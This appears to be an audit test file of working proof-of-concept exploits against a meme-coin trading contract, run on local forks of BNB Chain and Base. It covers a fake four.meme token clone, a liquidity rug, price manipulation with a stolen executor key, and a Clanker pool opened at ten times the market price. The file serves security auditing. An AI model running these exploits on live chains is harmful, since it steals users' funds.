/**
 * RektBull Meme Budgets: proofs for the second AI audit (Fable 5.2, 1 December 2026).
 *
 * Each test here DEMONSTRATES a finding on the contract as it is today: it passes while the weakness exists. When a
 * finding is fixed, turn its test round (assert the safe behaviour) and keep it as a regression test, as was done for
 * the earlier audits.
 *
 *   Local (stand-ins, no network needed):
 *     npx hardhat test test/memeBudgetsFable2.test.js
 *   The two proofs against the real launchpads run on local copies of BNB Chain and Base (read-only public RPCs;
 *   nothing is sent to a real chain). They are skipped if the RPC can't be reached, or with FABLE2_FORK=0.
 *   BSC_RPC_URL / BASE_MAINNET_RPC_URL choose the RPC, as for the repository's other fork checks.
 */
import assert from 'node:assert/strict';
import { describe, it, before } from 'node:test';
import { network } from 'hardhat';

const E18 = 10n ** 18n;
const DAY = 86400;
const V = { four: 1, v2: 2, virtuals: 3, clanker: 4 };

const ERC20 = [
  'function balanceOf(address) view returns (uint256)', 'function approve(address,uint256) returns (bool)',
  'function transfer(address,uint256) returns (bool)', 'function totalSupply() view returns (uint256)',
  'function deposit() payable',
];
const cloneCreationCode = impl => '0x3d602d80600a3d3981f3363d3d373d3d3d363d73' + impl.slice(2).toLowerCase() + '5af43d82803e903d91602b57fd5bf3';

async function failsWith(promise, pattern, iface) {
  let err = null;
  try { await (await promise).wait?.(); } catch (e) { err = e; }
  assert.ok(err, 'expected it to fail, but it went through');
  const data = String(err.data || '').match(/0x[0-9a-f]{8,}/i)?.[0];
  let decoded = '';
  try { const e = data && iface && iface.parseError(data); if (e) decoded = e.name; } catch { /* not ours */ }
  const text = [decoded, err.shortMessage, err.message, err.reason].filter(Boolean).join(' | ');
  if (pattern) assert.match(text, pattern, `failed, but for another reason: ${text.slice(0, 300)}`);
  return text;
}

// ─────────────────────────────────────────────────────────────────────────────
// Local proofs, on the repository's own stand-ins
// ─────────────────────────────────────────────────────────────────────────────

describe('Meme Budgets, second AI audit: local proofs', function () {
  let ethers, deployer, user, executor, attacker, feeWallet, stranger;
  let WBNB, impl, fourManager, v2f, bsc, grad, pairGrad;

  const now = async () => (await ethers.provider.getBlock('latest')).timestamp;
  const advance = async s => { await ethers.provider.send('evm_increaseTime', [s]); await ethers.provider.send('evm_mine', []); };
  const bal = (t, a) => new ethers.Contract(t.target || t, ERC20, ethers.provider).balanceOf(a.target || a.address || a);
  const params = async (fields = {}) => ({
    executor: executor.address, quote: WBNB.target, perTradeMax: E18 / 10n, periodMax: E18 / 2n, periodSecs: DAY, maxBuys: 5,
    totalMax: E18, maxMcap: 2n * 10n ** 24n, validUntil: (await now()) + 7 * DAY, maxLossBps: 2000, ...fields,
  });
  async function openBudget(signer, fields) {
    await (await bsc.connect(signer).openBudget(await params(fields))).wait();
    return bsc.budgetCount();
  }
  /** A clone of the four.meme token implementation, made and initialised by `maker` (NOT by four.meme). */
  async function cloneBy(maker, supply) {
    const tx = await (await maker.sendTransaction({ data: cloneCreationCode(impl.target) })).wait();
    const t = await ethers.getContractAt('MockFourToken', tx.contractAddress, maker);
    await (await t.init(maker.address, supply, WBNB.target)).wait();
    return t;
  }
  /** A v2 swap by hand (send in, take out), for market moves by other traders. */
  async function swap(pair, signer, tokenIn, amountIn, feeBps = 25n) {
    const [r0, r1] = await pair.getReserves();
    const in0 = (await pair.token0()).toLowerCase() === (tokenIn.target || tokenIn).toLowerCase();
    const [rIn, rOut] = in0 ? [r0, r1] : [r1, r0];
    await (await new ethers.Contract(tokenIn.target || tokenIn, ERC20, signer).transfer(pair.target, amountIn)).wait();
    const inFee = amountIn * (10_000n - feeBps);
    const out = inFee * rOut / (rIn * 10_000n + inFee);
    await (await pair.connect(signer).swap(in0 ? 0n : out, in0 ? out : 0n, signer.address, '0x')).wait();
    return out;
  }

  before(async function () {
    ({ ethers } = await network.create('local'));
    [deployer, user, executor, attacker, feeWallet, stranger] = await ethers.getSigners();
    WBNB = await ethers.deployContract('MockWrappedNative');
    impl = await ethers.deployContract('MockFourToken');
    fourManager = await ethers.deployContract('MockFourManager');
    await (await fourManager.setRate(1000)).wait();
    v2f = await ethers.deployContract('MockV2Factory');
    bsc = await ethers.deployContract('RektBullMemeBudgets', [{
      feeWallet: feeWallet.address, feeBps: 100, wrapped: WBNB.target, fourMemeManager: fourManager.target,
      fourMemeTokenImplementations: [impl.target], v2Factory: v2f.target, v2FeeBps: 25, virtualsBonding: ethers.ZeroAddress,
      virtualsRouter: ethers.ZeroAddress, virtualToken: ethers.ZeroAddress, clankerFactory: ethers.ZeroAddress, clankerHooks: [],
      clankerTickSpacing: 0, poolManager: ethers.ZeroAddress,
    }]);
    for (const s of [user, attacker, deployer, stranger]) await (await WBNB.connect(s).deposit({ value: 400n * E18 })).wait();
    await (await WBNB.connect(user).approve(bsc.target, ethers.MaxUint256)).wait();
    // A graduated coin with a deep pool: 100M coins and 100 WBNB (1,000,000 coins per WBNB).
    grad = await cloneBy(deployer, 10n ** 27n);
    pairGrad = await ethers.deployContract('MockV2Pair', [grad.target, WBNB.target, 25]);
    await (await grad.transfer(pairGrad.target, 10n ** 26n)).wait();
    await (await WBNB.transfer(pairGrad.target, 100n * E18)).wait();
    await (await pairGrad.sync()).wait();
    await (await v2f.setPair(grad.target, WBNB.target, pairGrad.target)).wait();
  });

  // M-1, on stand-ins. The same thing against four.meme's real token implementation is proved in the BNB Chain
  // section below.
  it("M-1 (stand-ins): a coin four.meme never made (a stranger's own clone of its token code) is bought, and the buy is taken whole", async function () {
    // The attacker (the hacked executor's owner) clones the token code and initialises it: all of a 1,000-unit supply
    // to themselves. four.meme's manager has never heard of this coin.
    const fake = await cloneBy(attacker, 1000n);
    // Their own pool for it at the v2 factory (anyone can create a pair), with all the coins and a dust of WBNB.
    const pair = await ethers.deployContract('MockV2Pair', [fake.target, WBNB.target, 25]);
    await (await fake.transfer(pair.target, 1000n)).wait();
    await (await WBNB.connect(attacker).transfer(pair.target, 1000n)).wait(); // 1,000 wei
    await (await pair.sync()).wait();
    await (await v2f.setPair(fake.target, WBNB.target, pair.target)).wait();

    const id = await openBudget(user, { maxMcap: 30n * E18 }); // a 30 WBNB market-cap ceiling
    const amountIn = E18 / 10n;
    const userBefore = await bal(WBNB, user);
    // The contract accepts the coin as "four.meme's", and the ceiling passes: the attacker chose the supply.
    await (await bsc.connect(executor).buy(id, fake.target, V.v2, amountIn, 1n)).wait();
    assert.equal(userBefore - await bal(WBNB, user), amountIn, 'the whole buy left the user');
    const hold = await bsc.holdOf(user.address);
    assert.ok(await bal(fake, hold) > 0n);

    // The pool is the attacker's: it now holds the user's WBNB (all but RektBull's 1% fee). In the real attack they
    // remove their liquidity (proved on BNB Chain below); here the stand-in pair has no LP token, so read its balance.
    const taken = await bal(WBNB, pair) - 1000n;
    assert.equal(taken, amountIn - amountIn / 100n, 'the attacker\'s pool holds 99% of what the user paid');
    // And the user's coins are worth nothing: selling every one back brings back less than 1% of the cost... of the
    // pool the attacker still owns. (No honest market exists for this coin.)
  });

  // L-1
  it("L-1: the executor's right to sell never ends: a year after the budget ended and was cancelled, and the approval revoked, a position is sold at its floor into a pushed-down pool", async function () {
    const id = await openBudget(user, { maxLossBps: 2000, perTradeMax: 5n * E18, periodMax: 5n * E18, totalMax: 5n * E18 }); // the user allows a 20% loss on an exit
    const amountIn = 5n * E18;
    await (await bsc.connect(executor).buy(id, grad.target, V.v2, amountIn, 1n)).wait();
    const hold = await bsc.holdOf(user.address);
    const coins = await bal(grad, hold);
    const pos = await bsc.positions(user.address, grad.target);
    assert.equal(pos.cost, amountIn);

    // The user stops everything they can stop: cancels the budget and revokes the approval. A year passes.
    await (await bsc.connect(user).cancelBudget(id)).wait();
    await (await WBNB.connect(user).approve(bsc.target, 0)).wait();
    await advance(365 * DAY);
    assert.equal((await bsc.budgets(id)).owner, ethers.ZeroAddress);

    // Meanwhile the coin did well: the market bought, and the position is now worth about 10 times its cost.
    await swap(pairGrad, stranger, WBNB, 220n * E18);
    const [r0, r1] = await pairGrad.getReserves();
    const gradIs0 = (await pairGrad.token0()).toLowerCase() === grad.target.toLowerCase();
    const [rc, rq] = gradIs0 ? [r0, r1] : [r1, r0];
    const worth = coins * rq / rc; // at the pool's price
    assert.ok(worth > 9n * amountIn, `the position is worth ${ethers.formatEther(worth)} WBNB`);

    // The executor's key is stolen. Its holder pushes the pool's price down with their own coins, has the contract
    // sell the user's position into it, then buys their coins back.
    await (await grad.connect(deployer).transfer(attacker.address, 5n * 10n ** 26n)).wait();
    const attackerBefore = await bal(WBNB, attacker);
    const attackerCoinsBefore = await bal(grad, attacker);
    const dumped = 60n * 10n ** 24n;
    const got = await swap(pairGrad, attacker, grad, dumped);
    const userBefore = await bal(WBNB, user);
    await (await bsc.connect(executor).sell(user.address, grad.target, V.v2, coins, 1n)).wait(); // still allowed
    const received = await bal(WBNB, user) - userBefore;
    // Buy back exactly the coins dumped, with the WBNB that came out of the pool.
    let spent = 0n;
    for (let need = dumped; need > 0n;) {
      const [a0, a1] = await pairGrad.getReserves();
      const [c, q] = gradIs0 ? [a0, a1] : [a1, a0];
      const out = need;
      const input = (q * out * 10_000n) / ((c - out) * 9975n) + 1n; // v2's getAmountIn
      await (await WBNB.connect(attacker).transfer(pairGrad.target, input)).wait();
      await (await pairGrad.connect(attacker).swap(gradIs0 ? out : 0n, gradIs0 ? 0n : out, attacker.address, '0x')).wait();
      spent += input; need -= out;
    }
    assert.equal(await bal(grad, attacker), attackerCoinsBefore, 'the attacker holds the same coins as before');
    const profit = await bal(WBNB, attacker) - attackerBefore;
    assert.ok(got > 0n && spent > 0n);

    const floor = amountIn * 8000n / 10_000n;
    assert.ok(received >= floor, 'the exit rule held: the floor was paid');
    assert.ok(received * 100n < worth * 15n, `the user got ${ethers.formatEther(received)} WBNB for a position worth ${ethers.formatEther(worth)}`);
    assert.ok(profit > worth / 2n, `the key's holder kept ${ethers.formatEther(profit)} WBNB`);
    assert.equal((await bsc.positions(user.address, grad.target)).budgetId, 0n);
    console.log(`    cost ${ethers.formatEther(amountIn)} WBNB, worth ${ethers.formatEther(worth)} at the pool's price; the user got ${ethers.formatEther(received)}; the key's holder kept ${ethers.formatEther(profit)}`);
  });

  // I-1
  it('I-1: after the owner empties a position straight from the hold, one unit of the coin sent to the hold keeps the old position alive and blocks their new budget from buying it', async function () {
    const id = await openBudget(user);
    await (await WBNB.connect(user).approve(bsc.target, ethers.MaxUint256)).wait();
    const coin = await cloneBy(deployer, 10n ** 27n);
    await (await coin.transfer(fourManager.target, 10n ** 26n)).wait();
    await (await bsc.connect(executor).buy(id, coin.target, V.four, E18 / 100n, 1n)).wait();
    const hold = await ethers.getContractAt('RektBullMemeHold', await bsc.holdOf(user.address));
    // The owner takes the coins out on the hold itself (the path the docs give for when the budget contract fails),
    // cancels the budget and opens a new one, with a new executor.
    await (await hold.connect(user).send(coin.target, user.address, await bal(coin, hold))).wait();
    await (await bsc.connect(user).cancelBudget(id)).wait();
    const id2 = await openBudget(user, { executor: stranger.address });
    // Anyone sends one unit of the coin to the hold.
    await (await coin.connect(deployer).transfer(hold.target, 1n)).wait();
    await failsWith(bsc.connect(stranger).buy(id2, coin.target, V.four, E18 / 100n, 1n), /PositionElsewhere/, bsc.interface);
    // The old position is still there, under the old executor.
    const p = await bsc.positions(user.address, coin.target);
    assert.equal(p.budgetId, id);
    assert.equal(p.executor, executor.address);
    // Only the owner's withdraw() clears it.
    await (await bsc.connect(user).withdraw(coin.target)).wait();
    await (await bsc.connect(stranger).buy(id2, coin.target, V.four, E18 / 100n, 1n)).wait();
  });

  // I-2
  it('I-2: a budget whose ceiling is set very high ("no ceiling") can never buy: the check overflows', async function () {
    const id = await openBudget(user, { maxMcap: ethers.MaxUint256 });
    const coin = await cloneBy(deployer, 10n ** 27n);
    await (await coin.transfer(fourManager.target, 10n ** 26n)).wait();
    const text = await failsWith(bsc.connect(executor).buy(id, coin.target, V.four, E18 / 100n, 1n), null, bsc.interface);
    assert.match(text, /overflow|panic|0x11/i, text.slice(0, 200));
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// M-1 against four.meme's real token implementation, on a local copy of BNB Chain
// ─────────────────────────────────────────────────────────────────────────────

const FORK = process.env.FABLE2_FORK !== '0';
async function fork(name) {
  if (!FORK) return null;
  try {
    const c = await network.create(name);
    await c.ethers.provider.send('evm_mine', []);
    return c.ethers;
  } catch (e) {
    console.log(`  (skipping ${name}: ${String(e.message).slice(0, 120)})`);
    return null;
  }
}

describe("Meme Budgets, second AI audit: M-1 on a copy of BNB Chain (four.meme's real token code)", function () {
  const P = { // src/trade/memeBudgetParams.js, bsc
    wrapped: '0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c',
    manager: '0x5c952063c7fc8610ffdb798152d69f0b9550762b',
    impl: '0x7330d8865f4b6800b72bdd73e2007833a5d45c94',
    factory: '0xca143ce32fe78f1f7019d7d551a6402fc5350c73',
  };
  const REAL_COIN = '0x018625bb08dd3dfdf764126bdca90932c936ffff'; // a graduated four.meme coin (docs/BUDGET_ORDERS.md)
  const FOUR_TOKEN = [
    ...ERC20,
    'function init(((uint256,address,string,string,uint256),address,address,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256,uint256) p)',
    'function quote() view returns (address)', 'function owner() view returns (address)', 'function setMode(uint256)',
    'function _mode() view returns (uint256)', 'function setMigratedPool(address,bool)',
  ];
  let ethers;
  before(async function () { ethers = await fork('bscMainnetFork'); });

  it("a stranger's clone of four.meme's token code passes as four.meme's coin; the buy lands in the stranger's own pool and they take 99% of it", async function (t) {
    if (!ethers) return t.skip('no BNB Chain RPC');
    const [deployer, user, executor, attacker, feeWallet] = await ethers.getSigners();
    const budgets = await ethers.deployContract('RektBullMemeBudgets', [{
      feeWallet: feeWallet.address, feeBps: 100, wrapped: P.wrapped, fourMemeManager: P.manager, fourMemeTokenImplementations: [P.impl],
      v2Factory: P.factory, v2FeeBps: 25, virtualsBonding: ethers.ZeroAddress, virtualsRouter: ethers.ZeroAddress, virtualToken: ethers.ZeroAddress,
      clankerFactory: ethers.ZeroAddress, clankerHooks: [], clankerTickSpacing: 0, poolManager: ethers.ZeroAddress,
    }]);
    const wbnb = new ethers.Contract(P.wrapped, ERC20, ethers.provider);
    const manager = new ethers.Contract(P.manager, ['function _tokenInfos(address) view returns (address base, address quote, uint256 template, uint256 totalSupply, uint256 maxOffers, uint256 maxRaising, uint256 launchTime, uint256 offers, uint256 funds, uint256 lastPrice, uint256 K, uint256 T, uint256 status)'], ethers.provider);

    // 1. The attacker deploys an EIP-1167 clone of four.meme's token implementation and initialises it themselves:
    //    init() has no caller check. Supply: 1,000 coins, all to the caller. Quote: WBNB. The caller becomes its owner.
    const made = await (await attacker.sendTransaction({ data: cloneCreationCode(P.impl) })).wait();
    const fake = new ethers.Contract(made.contractAddress, FOUR_TOKEN, attacker);
    const supply = 1000n * E18;
    await (await fake.init([[supply, P.wrapped, 'Fake', 'FAKE', supply], attacker.address, attacker.address, 1, 3, 4, 10, 75, 11, 0, 0, 5n * 10n ** 22n, 10n ** 22n])).wait();
    assert.equal(await fake.owner(), attacker.address, 'the attacker owns the coin');
    assert.equal((await fake.quote()).toLowerCase(), P.wrapped.toLowerCase());
    assert.equal(await fake.balanceOf(attacker.address), supply);
    assert.equal(await ethers.provider.getCode(fake.target), await ethers.provider.getCode(REAL_COIN), 'the same code as a real four.meme coin');
    // four.meme itself knows a real coin and not this one: this is the check the contract is missing.
    assert.equal((await manager._tokenInfos(REAL_COIN)).base.toLowerCase(), REAL_COIN);
    assert.equal((await manager._tokenInfos(fake.target)).base, ethers.ZeroAddress, 'four.meme never made it');

    // 2. Its PancakeSwap v2 pool with WBNB, created and funded by the attacker: every coin and 0.0001 WBNB.
    await (await fake.setMode(0)).wait(); // normal transfers (the owner's switch)
    const factory = new ethers.Contract(P.factory, ['function createPair(address,address) returns (address)', 'function getPair(address,address) view returns (address)'], attacker);
    await (await factory.createPair(fake.target, P.wrapped)).wait();
    const pair = new ethers.Contract(await factory.getPair(fake.target, P.wrapped), [...ERC20, 'function mint(address) returns (uint256)', 'function burn(address) returns (uint256,uint256)'], attacker);
    await (await fake.setMigratedPool(pair.target, true)).wait().catch(() => {});
    await (await wbnb.connect(attacker).deposit({ value: E18 })).wait();
    const attackerStart = await wbnb.balanceOf(attacker.address);
    await (await fake.transfer(pair.target, supply)).wait();
    await (await wbnb.connect(attacker).transfer(pair.target, E18 / 10_000n)).wait();
    await (await pair.mint(attacker.address)).wait();

    // 3. A user's budget: 1 WBNB a buy, and a market-cap ceiling of 30 WBNB (a small coin).
    await (await wbnb.connect(user).deposit({ value: 2n * E18 })).wait();
    await (await wbnb.connect(user).approve(budgets.target, 2n * E18)).wait();
    const t0 = (await ethers.provider.getBlock('latest')).timestamp;
    await (await budgets.connect(user).openBudget({
      executor: executor.address, quote: P.wrapped, perTradeMax: E18, periodMax: E18, periodSecs: DAY, maxBuys: 5,
      totalMax: 2n * E18, maxMcap: 30n * E18, validUntil: t0 + 7 * DAY, maxLossBps: 0,
    })).wait();
    const id = await budgets.budgetCount();

    // 4. The stolen executor key buys the fake coin. Every onchain check passes.
    const userBefore = await wbnb.balanceOf(user.address);
    await (await budgets.connect(executor).buy(id, fake.target, V.v2, E18, 1n)).wait();
    const paid = userBefore - await wbnb.balanceOf(user.address);
    assert.equal(paid, E18);
    const hold = await budgets.holdOf(user.address);
    const held = await fake.balanceOf(hold);
    assert.ok(held > 0n);

    // 5. The attacker removes their liquidity: the user's WBNB is theirs.
    await (await pair.transfer(pair.target, await pair.balanceOf(attacker.address))).wait();
    await (await pair.burn(attacker.address)).wait();
    const gain = await wbnb.balanceOf(attacker.address) - attackerStart;
    assert.ok(gain * 100n >= paid * 98n, `the attacker took ${ethers.formatEther(gain)} of the ${ethers.formatEther(paid)} WBNB`);
    console.log(`    the user paid ${ethers.formatEther(paid)} WBNB; the attacker left with ${ethers.formatEther(gain)}; RektBull's fee wallet got ${ethers.formatEther(await wbnb.balanceOf(feeWallet.address))}`);

    // 6. As the coin's owner, the attacker also holds its transfer switch (setMode), which four.meme holds for its
    //    own coins only until they graduate. Whether a mode stops the hold's transfers is reported, not asserted.
    const holdC = await ethers.getContractAt('RektBullMemeHold', hold);
    for (const mode of [1n, 2n]) {
      let set = true;
      try { await (await fake.setMode(mode)).wait(); } catch { set = false; }
      let blocked = false;
      try { await holdC.connect(user).send.staticCall(fake.target, user.address, held); } catch { blocked = true; }
      console.log(`    owner sets transfer mode ${mode}: ${set ? 'accepted' : 'refused'}; the user's withdrawal is ${blocked ? 'BLOCKED' : 'not blocked'}`);
    }
  });
});

// ─────────────────────────────────────────────────────────────────────────────
// M-2 against Clanker's real factory and hook and Uniswap v4, on a local copy of Base
// ─────────────────────────────────────────────────────────────────────────────

describe("Meme Budgets, second AI audit: M-2 on a copy of Base (Clanker's real hook and Uniswap v4)", function () {
  const P = { // src/trade/memeBudgetParams.js, base
    wrapped: '0x4200000000000000000000000000000000000006',
    v2Factory: '0x8909dc15e40173ff4699343b6eb8132c65e18ec6',
    bonding: '0x1a540088125d00dd3990f9da45ca0859af4d3b01', frouter: '0x02fe8ec3d9bbf7318eb54590bcc39198a8b47ded',
    virtual: '0x0b3e328455c4059eeb9e3f84b5543f74e24e7e1b', clanker: '0xe85a59c628f7d27878aceb4bf3b35733630083a9',
    hooks: ['0xb429d62f8f3bffb98cdb9569533ea23bf0ba28cc', '0xd60d6b218116cfd801e28f78d011a203d2b068cc'],
    poolManager: '0x498581ff718922c3f8e6a244956af099b2652b2b',
  };
  // A real Clanker coin whose own pool with WETH uses tick spacing 100 (created at Base block 64,641,751), so the
  // pool the contract builds for it (tick spacing 200) did not exist: "one used 100 and isn't supported".
  const COIN = '0x1977c684ffa89c1196494fac244daa263a79fe21';
  const HOOK = P.hooks[0];
  const POSM = '0x7c5f5a4bbd8fd63184577525326123b519429bdc'; // Uniswap v4 PositionManager on Base
  const PERMIT2 = '0x000000000022D473030F116dDEE9F6B43aC78BA3';
  const STATE_VIEW = '0xa3c0c9b65bad0b08107aa264b0f3db444b867a71';
  let ethers;
  before(async function () { ethers = await fork('baseMainnetFork'); });

  it("anyone opens the pool the contract will use for a real Clanker coin, at their own price; the buy goes there, at 10 times the market, and they take the WETH", async function (t) {
    if (!ethers) return t.skip('no Base RPC');
    const [deployer, user, executor, attacker, feeWallet] = await ethers.getSigners();
    const coder = ethers.AbiCoder.defaultAbiCoder();
    const KEY = 'tuple(address currency0, address currency1, uint24 fee, int24 tickSpacing, address hooks)';
    const poolId = spacing => ethers.keccak256(coder.encode(['address', 'address', 'uint24', 'int24', 'address'], [COIN, P.wrapped, 0x800000, spacing, HOOK]));
    const view = new ethers.Contract(STATE_VIEW, ['function getSlot0(bytes32) view returns (uint160 sqrtPriceX96, int24 tick, uint24 protocolFee, uint24 lpFee)', 'function getLiquidity(bytes32) view returns (uint128)'], ethers.provider);
    const coin = new ethers.Contract(COIN, ERC20, ethers.provider);
    const weth = new ethers.Contract(P.wrapped, ERC20, ethers.provider);
    assert.ok(COIN.toLowerCase() < P.wrapped.toLowerCase(), 'the coin is currency0');

    const factory = new ethers.Contract(P.clanker, ['function deploymentInfoForToken(address) view returns (address token, address hook, address locker)'], ethers.provider);
    const info = await factory.deploymentInfoForToken(COIN);
    assert.equal(info.token.toLowerCase(), COIN, "Clanker's factory lists the coin");
    assert.equal(info.hook.toLowerCase(), HOOK);

    // The coin's real market: its own pool (tick spacing 100). The pool the contract would use doesn't exist yet.
    const real = await view.getSlot0(poolId(100));
    assert.ok(real.sqrtPriceX96 > 0n && await view.getLiquidity(poolId(100)) > 0n, 'the real pool trades');
    assert.equal((await view.getSlot0(poolId(200))).sqrtPriceX96, 0n, "the contract's pool doesn't exist");
    const supply = await coin.totalSupply();
    const realPrice = 1.0001 ** Number(real.tick); // WETH per coin (both 18 decimals)
    const realMcap = realPrice * Number(supply) / 1e18;

    const budgets = await ethers.deployContract('RektBullMemeBudgets', [{
      feeWallet: feeWallet.address, feeBps: 100, wrapped: P.wrapped, fourMemeManager: ethers.ZeroAddress, fourMemeTokenImplementations: [],
      v2Factory: P.v2Factory, v2FeeBps: 30, virtualsBonding: P.bonding, virtualsRouter: P.frouter, virtualToken: P.virtual,
      clankerFactory: P.clanker, clankerHooks: P.hooks, clankerTickSpacing: 200, poolManager: P.poolManager,
    }]);

    // 1. The attacker opens that pool on Clanker's hook (initializePoolOpen takes any caller), at 10 times the market.
    const hook = new ethers.Contract(HOOK, [`function initializePoolOpen(address clanker, address pairedToken, int24 tickIfToken0IsClanker, int24 tickSpacing, bytes poolData) returns (${KEY})`], attacker);
    const tick0 = Math.ceil((Number(real.tick) + Math.log(10) / Math.log(1.0001)) / 200) * 200;
    const poolData = coder.encode(['tuple(address,bytes,bytes)'], [[ethers.ZeroAddress, '0x', coder.encode(['uint24', 'uint24'], [10000, 10000])]]);
    await (await hook.initializePoolOpen(COIN, P.wrapped, tick0, 200, poolData)).wait();
    const mine = await view.getSlot0(poolId(200));
    assert.equal(Number(mine.tick), tick0);
    const myPrice = 1.0001 ** tick0;

    // 2. ...and puts coins for sale in it, just above that price. (The coins: bought on the market in a real attack;
    //    here moved from the PoolManager's balance, a test shortcut. They cost a tenth of what the user will pay.)
    const amountIn = E18 / 100n; // the user's buy: 0.01 WETH
    const need = BigInt(Math.floor(Number(amountIn) / myPrice * 1.3));
    await ethers.provider.send('hardhat_impersonateAccount', [P.poolManager]);
    await ethers.provider.send('hardhat_setBalance', [P.poolManager, '0x56BC75E2D63100000']);
    await (await coin.connect(await ethers.getSigner(P.poolManager)).transfer(attacker.address, need)).wait();
    await ethers.provider.send('hardhat_stopImpersonatingAccount', [P.poolManager]);
    const sa = 1.0001 ** (tick0 / 2), sb = 1.0001 ** ((tick0 + 200) / 2);
    const liquidity = BigInt(Math.floor(Number(need) * 0.98 * sa * sb / (sb - sa)));
    const posm = new ethers.Contract(POSM, ['function modifyLiquidities(bytes unlockData, uint256 deadline) payable', 'function nextTokenId() view returns (uint256)'], attacker);
    const permit2 = new ethers.Contract(PERMIT2, ['function approve(address token, address spender, uint160 amount, uint48 expiration)'], attacker);
    await (await coin.connect(attacker).approve(PERMIT2, ethers.MaxUint256)).wait();
    await (await permit2.approve(COIN, POSM, need, 2n ** 47n)).wait();
    const key = [COIN, P.wrapped, 0x800000, 200, HOOK];
    const tokenId = await posm.nextTokenId();
    const deadline = 2n ** 40n;
    await (await posm.modifyLiquidities(coder.encode(['bytes', 'bytes[]'], ['0x020d', [
      coder.encode([KEY, 'int24', 'int24', 'uint256', 'uint128', 'uint128', 'address', 'bytes'], [key, tick0, tick0 + 200, liquidity, need, 0, attacker.address, '0x']),
      coder.encode(['address', 'address'], [COIN, P.wrapped]),
    ]]), deadline)).wait();
    const attackerCoins = need; // what the attacker put up, in all
    const attackerWethBefore = await weth.balanceOf(attacker.address);

    // 3. A user's budget in WETH, with a ceiling 20 times the coin's market cap (they'd accept the coin much higher).
    await (await weth.connect(user).deposit({ value: E18 })).wait();
    await (await weth.connect(user).approve(budgets.target, E18)).wait();
    const t0 = (await ethers.provider.getBlock('latest')).timestamp;
    const maxMcap = BigInt(Math.floor(realMcap * 20)) * E18;
    await (await budgets.connect(user).openBudget({
      executor: executor.address, quote: P.wrapped, perTradeMax: amountIn, periodMax: amountIn, periodSecs: DAY, maxBuys: 5,
      totalMax: amountIn, maxMcap, validUntil: t0 + 7 * DAY, maxLossBps: 0,
    })).wait();

    // 4. The stolen executor key buys. The contract rebuilds "the coin's pool" and lands in the attacker's.
    const userBefore = await weth.balanceOf(user.address);
    await (await budgets.connect(executor).buy(await budgets.budgetCount(), COIN, V.clanker, amountIn, 1n)).wait();
    const paid = userBefore - await weth.balanceOf(user.address);
    const delivered = await coin.balanceOf(await budgets.holdOf(user.address));
    const worth = Number(delivered) * realPrice; // at the coin's real market price, in wei of WETH
    assert.ok(paid > amountIn * 9n / 10n, 'the buy went through');
    assert.ok(worth < Number(paid) * 0.15, `the user paid ${ethers.formatEther(paid)} WETH for coins worth ${(worth / 1e18).toFixed(6)} on the real market`);

    // 5. The attacker closes their position: the user's WETH, and the coins that weren't sold.
    await (await posm.modifyLiquidities(coder.encode(['bytes', 'bytes[]'], ['0x0311', [
      coder.encode(['uint256', 'uint128', 'uint128', 'bytes'], [tokenId, 0, 0, '0x']),
      coder.encode(['address', 'address', 'address'], [COIN, P.wrapped, attacker.address]),
    ]]), deadline)).wait();
    const wethGain = await weth.balanceOf(attacker.address) - attackerWethBefore;
    const coinsGone = attackerCoins - await coin.balanceOf(attacker.address);
    const net = Number(wethGain) - Number(coinsGone) * realPrice;
    assert.ok(Number(wethGain) > Number(paid) * 0.9, `the attacker took ${ethers.formatEther(wethGain)} of the ${ethers.formatEther(paid)} WETH`);
    assert.ok(net > Number(paid) * 0.8, 'and gave coins worth a tenth of it');
    console.log(`    market price x10 pool: the user paid ${ethers.formatEther(paid)} WETH for coins worth ${(worth / 1e18).toFixed(6)}; the attacker took ${ethers.formatEther(wethGain)} WETH (net of the coins: ${(net / 1e18).toFixed(6)})`);
  });
});
